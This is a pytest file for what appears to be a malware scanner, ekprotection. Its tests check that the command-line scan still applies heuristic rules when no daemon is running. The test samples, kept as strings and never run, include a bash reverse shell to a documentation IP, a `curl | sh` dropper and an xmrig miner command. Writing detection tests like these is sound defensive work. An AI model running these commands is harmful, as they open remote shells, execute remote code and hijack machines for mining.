"""
tests/test_cli_scan_heuristics.py
=================================
`ekp scan` sem daemon (socket fora do ar, ou de outro usuário) montava o
ScanEngine sem HeuristicEngine: sobrava só assinatura por hash, e um
reverse shell saía LIMPO com código 0, enquanto `ekp heuristics analyze`
no mesmo arquivo dava crítico (ERP #25, 2026-12-02).

As amostras são texto inofensivo, só escritas, nunca executadas. O
`daemon.socket_path` aponta para um caminho que não existe dentro do
tmp_path, para nunca falar com um daemon real da máquina.
"""

from __future__ import annotations

import json
import os
import subprocess
import sys
from pathlib import Path

import pytest

from ekprotection.cli.scan_commands import _build_engine
from ekprotection.scanner.result import ScanVerdict

# Reverse shell (regra crítica H006) e dropper `curl | sh` (H005, alto).
REVERSE_SHELL = "#!/bin/bash\nbash -i >& /dev/tcp/198.51.100.7/4444 0>&1\n"
DROPPER = ("#!/bin/sh\ncurl -s http://198.51.100.7/x | sh\n"
           "./xmrig -o stratum+tcp://pool.example:3333\n")
CLEAN = "#!/bin/sh\necho ola\n"


@pytest.fixture
def tmp_path(tmp_fora_de_area_temp: Path) -> Path:
    """Neste módulo o tmp_path nunca fica em área temporária do sistema.

    Os testes de veredito LIMPO dependem disso: um script em /tmp sai como
    "executável em diretório suspeito" (regra correta do produto) e o teste
    falhava conforme o --basetemp/TMPDIR de quem rodava (VPS, 31/12/2026).
    """
    return tmp_fora_de_area_temp


def _write_config(tmp_path: Path, extra: str = "") -> Path:
    config = tmp_path / "config.yaml"
    config.write_text(
        "daemon:\n"
        f"  socket_path: {tmp_path / 'sem-daemon' / 'daemon.sock'}\n"
        "quarantine:\n  auto_quarantine_critical: false\n"
        "signatures:\n  auto_update: false\n" + extra
    )
    config.chmod(0o600)
    return config


def _sample(dirpath: Path, name: str, body: str) -> Path:
    dirpath.mkdir(parents=True, exist_ok=True)
    p = dirpath / name
    p.write_text(body)
    return p


def _ekp(tmp_path: Path, config: Path, *args: str) -> subprocess.CompletedProcess:
    env = dict(os.environ, EKP_DATA_DIR=str(tmp_path / "data"),
               PYTHONIOENCODING="utf-8", COLUMNS="200")
    env.pop("EKP_CONFIG", None)
    return subprocess.run(
        [sys.executable, "-m", "ekprotection", *args, "--config", str(config)],
        env=env, capture_output=True, text=True, timeout=60,
    )


class TestBuildEngine:
    def test_engine_has_heuristics(self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
        monkeypatch.setenv("EKP_DATA_DIR", str(tmp_path / "data"))
        config = _write_config(tmp_path)
        _, engine, sig_db = _build_engine(str(config))
        try:
            assert engine._heuristics is not None
            res = engine.scan_file(_sample(tmp_path / "a", "rev.sh", REVERSE_SHELL))
            assert res.verdict == ScanVerdict.THREAT
            assert res.risk_level == "crítico"
        finally:
            sig_db.close()

    def test_clean_script_stays_clean(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch,
    ) -> None:
        monkeypatch.setenv("EKP_DATA_DIR", str(tmp_path / "data"))
        config = _write_config(tmp_path)
        _, engine, sig_db = _build_engine(str(config))
        try:
            res = engine.scan_file(_sample(tmp_path / "a", "ok.sh", CLEAN))
            assert res.verdict == ScanVerdict.CLEAN
        finally:
            sig_db.close()

    def test_heuristics_disabled_in_config_is_respected(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch,
    ) -> None:
        monkeypatch.setenv("EKP_DATA_DIR", str(tmp_path / "data"))
        config = _write_config(tmp_path, "heuristics:\n  enabled: false\n")
        _, engine, sig_db = _build_engine(str(config))
        try:
            res = engine.scan_file(_sample(tmp_path / "a", "rev.sh", REVERSE_SHELL))
            assert res.verdict == ScanVerdict.CLEAN
        finally:
            sig_db.close()

    def test_disabled_rule_is_respected(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch,
    ) -> None:
        monkeypatch.setenv("EKP_DATA_DIR", str(tmp_path / "data"))
        config = _write_config(tmp_path, "heuristics:\n  disabled_rules: [H006]\n")
        _, engine, sig_db = _build_engine(str(config))
        try:
            res = engine.scan_file(_sample(tmp_path / "a", "rev.sh", REVERSE_SHELL))
            assert "H006" not in (res.threat_name or "")
        finally:
            sig_db.close()

    def test_direct_scan_never_quarantines(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch,
    ) -> None:
        # Sem daemon não há QuarantineManager: o laudo sai, o arquivo fica.
        monkeypatch.setenv("EKP_DATA_DIR", str(tmp_path / "data"))
        config = _write_config(tmp_path, "").read_text().replace(
            "auto_quarantine_critical: false", "auto_quarantine_critical: true")
        (tmp_path / "config.yaml").write_text(config)
        _, engine, sig_db = _build_engine(str(tmp_path / "config.yaml"))
        try:
            p = _sample(tmp_path / "a", "rev.sh", REVERSE_SHELL)
            assert engine.scan_file(p).verdict == ScanVerdict.THREAT
            assert p.exists()
        finally:
            sig_db.close()


class TestCliWithoutDaemon:
    def test_scan_file_reverse_shell_is_threat(self, tmp_path: Path) -> None:
        config = _write_config(tmp_path)
        p = _sample(tmp_path / "a", "rev.sh", REVERSE_SHELL)
        done = _ekp(tmp_path, config, "scan", "file", str(p), "--json")
        assert "Traceback" not in done.stdout + done.stderr, done.stderr[-2000:]
        assert done.returncode == 1, done.stdout[-2000:]
        data = json.loads(done.stdout)
        assert data["verdict"] == "threat"
        assert data["risk_level"] == "crítico"

    def test_scan_file_dropper_is_threat(self, tmp_path: Path) -> None:
        config = _write_config(tmp_path)
        p = _sample(tmp_path / "a", "upd.sh", DROPPER)
        done = _ekp(tmp_path, config, "scan", "file", str(p), "--json")
        assert done.returncode == 1, done.stdout[-2000:]
        data = json.loads(done.stdout)
        # H005 sozinho = risco alto → "suspicious" (mesmo laudo do daemon).
        assert data["verdict"] == "suspicious"
        assert data["risk_level"] == "alto"

    def test_scan_file_clean_exit_zero(self, tmp_path: Path) -> None:
        config = _write_config(tmp_path)
        p = _sample(tmp_path / "a", "ok.sh", CLEAN)
        done = _ekp(tmp_path, config, "scan", "file", str(p), "--json")
        assert done.returncode == 0, done.stdout[-2000:]
        assert json.loads(done.stdout)["verdict"] == "clean"

    def test_scan_paths_counts_heuristic_threats(self, tmp_path: Path) -> None:
        config = _write_config(tmp_path)
        d = tmp_path / "pasta"
        _sample(d, "rev.sh", REVERSE_SHELL)
        _sample(d, "upd.sh", DROPPER)
        _sample(d, "ok.sh", CLEAN)
        done = _ekp(tmp_path, config, "scan", "paths", str(d), "--json")
        assert "Traceback" not in done.stdout + done.stderr, done.stderr[-2000:]
        assert done.returncode == 1, done.stdout[-2000:]
        report = json.loads(done.stdout)
        assert report["scanned_files"] == 3
        assert report["threats_found"] == 2
